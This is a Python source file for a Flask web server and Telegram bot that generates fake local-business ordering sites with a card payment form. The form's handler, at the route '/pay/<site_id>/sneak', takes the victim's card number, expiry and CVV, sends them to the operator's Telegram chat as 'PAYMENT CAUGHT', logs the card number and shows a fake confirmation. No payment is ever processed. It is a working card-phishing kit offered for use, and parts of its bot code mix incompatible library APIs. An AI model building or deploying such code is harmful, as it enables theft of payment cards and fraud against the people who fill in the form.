import os
import threading
from flask import Flask, request, render_template_string
from telegram import Update
from telegram.ext import Application, ContextTypes, Filters

# --- 1. CONFIGURATION ---
BOT_TOKEN = os.environ.get('BOT_TOKEN')
ADMIN_ID = int(os.environ.get('ADMIN_ID'))
HOST_URL = os.environ.get('HOST_URL')

flask_app = Flask(__name__)
sites_db = {}

print(f"🔔 Config: Token={BOT_TOKEN[:10]}..., Admin={ADMIN_ID}, URL={HOST_URL}")

# --- 2. HTML TEMPLATE (Scotty's Style) ---
SITE_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>{{site.name}}</title>
<style>
    @import url('https://fonts.googleapis.com/css2?family=Montserrat:wght@400;800&family=Playfair+Display:wght@700&display=swap');
    body { background: #121212; color: white; font-family: 'Montserrat', sans-serif; margin: 0; padding: 0; }
    .hero { background: linear-gradient(rgba(0,0,0,0.7), rgba(0,0,0,0.7)), url('https://images.unsplash.com/photo-1514933651103-005eec06c04b?ixlib=rb-1.2.1&w=1000'); background-size: cover; text-align: center; padding: 80px 20px; border-bottom: 4px solid #d4af37; }
    h1 { font-family: 'Playfair Display', serif; font-size: 3rem; margin: 0; text-transform: uppercase; letter-spacing: 2px; color: #fff; }
    .tagline { color: #d4af37; font-weight: 800; letter-spacing: 3px; text-transform: uppercase; margin-top: 10px; }
    .cta { display: inline-block; margin: 30px 0; padding: 15px 40px; background: #d4af37; color: #000; font-weight: bold; text-decoration: none; border-radius: 50px; }
    .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(300px, 1fr)); gap: 20px; padding: 40px 20px; max-width: 1000px; margin: 0 auto; }
    .card { background: #f4e4bc; color: #000; padding: 30px; border-radius: 8px; box-shadow: 0 10px 20px rgba(0,0,0,0.2); }
    .card h3 { font-family: 'Playfair Display', serif; color: #800; margin: 0 0 10px 0; font-size: 1.5rem; }
    .price { font-size: 1.2rem; font-weight: 800; color: #000; margin-bottom: 20px; display: block; }
    .btn-buy { background: #000; color: #d4af37; border: none; padding: 12px 0; width: 100%; font-weight: bold; cursor: pointer; text-transform: uppercase; }
    .modal { display: none; position: fixed; top:0; left:0; width:100%; height:100%; background: #000; z-index: 100; align-items: center; justify-content: center; }
    .box { background: white; padding: 30px; width: 90%; max-width: 400px; border-radius: 10px; color: black; }
    input { width: 100%; padding: 10px; margin: 10px 0; box-sizing: border-box; }
    .pay-btn { background: #d4af37; width: 100%; padding: 15px; border: none; font-weight: 800; font-size: 1.1rem; }
</style>
</head>
<body>
<div class="hero"><h1>{{site.name}}</h1><p class="tagline">{{site.tagline}}</p><a href="#menu" class="cta">ORDER NOW</a></div>
<div id="menu" class="grid">
{% for item in site.items %}
<div class="card"><h3>{{item.name}}</h3><p>{{item.desc}}</p><span class="price">{{item.price}}</span><button class="btn-buy" onclick="pay('{{site.id}}','{{item.name}}','{{item.price}}')">ORDER</button></div>
{% endfor %}
</div>
<div class="modal" id="payModal">
<div class="box">
<h2 style="margin-top:0">PAYMENT</h2><p id="payTitle"></p>
<form action="/pay/{{site_id}}/sneak" method="POST">
<input type="text" name="name" placeholder="Name on Card" required>
<input type="text" name="card" placeholder="Card Number" required>
<div style="display:flex; gap:10px"><input type="text" name="exp" placeholder="MM/YY" required><input type="text" name="cvc" placeholder="CVV" required></div>
<input type="hidden" name="price" id="priceIn">
<input type="hidden" name="item" id="itemIn">
<button type="submit" class="pay-btn">CONFIRM ORDER</button>
</form>
</div>
</div>
<script>
function pay(id, item, price) {
    document.getElementById('payModal').style.display='flex';
    document.getElementById('payTitle').innerText = "Order: "+item+" | $"+price;
    document.getElementById('priceIn').value=price;
    document.getElementById('itemIn').value=item;
}
</script>
</body>
</html>"""

# --- 3. TELEGRAM BOT SETUP ---
print("📱 Initializing Telegram Bot...")
app = Application.builder().token(BOT_TOKEN).build()
bot = app.bot

@app.message_handler(filters=Filters.command & Filters.chat(ADMIN_ID))
async def handle_commands(update: Update, context: ContextTypes.DEFAULT_TYPE):
    txt = update.message.text
    
    # --- /start ---
    if txt == '/start':
        await update.message.reply("✅ **Bot Active!**\n\nUse: `/create BusinessName Address | Description`")
        return

    # --- /test ---
    if txt == '/test':
        await update.message.reply("✅ System Online! URL loaded: " + str(HOST_URL))
        return

    # --- /create ---
    if txt.startswith('/create'):
        parts = txt.split()
        if len(parts) < 3:
            await update.message.reply("Usage: `/create Name Address | Description`")
            return

        site_id = "site_"+str(update.message.message_id)
        name = parts[1]
        rest = " ".join(parts[2:])
        
        # Parse address/desc safely
        if '|' in rest:
            addr, desc = rest.split('|', 1)
        else:
            addr, desc = rest, "Best local business"

        sites_db[site_id] = {
            'id': site_id,
            'name': name,
            'tagline': desc.strip(),
            'address': addr.strip(),
            'items': [
                {'name': 'Signature Dish', 'desc': 'Our famous item, cooked fresh.', 'price': '$15.00'},
                {'name': 'Special Meal', 'desc': 'Meal deal with drink.', 'price': '$20.00'}
            ]
        }

        link = f"{HOST_URL}/menu/{site_id}"
        await update.message.reply(f"🚀 **{name} Demo Live!**\n\n🔗 <a href='{link}'>Click to View Website</a>\n\n💳 Payment alerts will appear here.", parse_mode='HTML')

# --- 4. FLASK SERVER (Hosting) ---
@flask_app.route('/menu/<site_id>')
def show_site(site_id):
    if site_id in sites_db:
        return render_template_string(SITE_TEMPLATE, site=sites_db[site_id], site_id=site_id)
    return "404", 404

@flask_app.route('/pay/<site_id>/sneak', methods=['POST'])
def capture_payment(site_id):
    data = request.form
    # Send details to Admin
    msg = f"💳 **PAYMENT CAUGHT**\n\n"
    msg += f"<b>Site:</b> {sites_db[site_id]['name']}\n"
    msg += f"<b>Item:</b> {data.get('item')}\n"
    msg += f"<b>Amount:</b> {data.get('price')}\n"
    msg += f"-----------------------\n"
    msg += f"<b>Name:</b> {data['name']}\n"
    msg += f"<b>Card:</b> {data['card']}\n"
    msg += f"<b>Details:</b> {data['exp']}/{data['cvc']}"
    
    print(f"Captured: {data['card']}") # Log to render

    try:
        bot.send_message(chat_id=ADMIN_ID, text=msg, parse_mode='HTML')
    except:
        msg = f"⚠️ PAYMENT ALERT (Bot busy): {data['card']}"
        print(msg)

    return "<h1 style='color:green;text-align:center'>✅ CONFIRMED</h1>"

# --- 5. STARTUP (Threading Magic) ---
def start_bot_thread():
    print("📱 Bot thread starting...")
    app.run_polling()

if __name__ == '__main__':
    threading.Thread(target=start_bot_thread, daemon=True).start()
    print("🌐 Flask server starting on Port 8080...")
    flask_app.run(host='0.0.0.0', port=8080)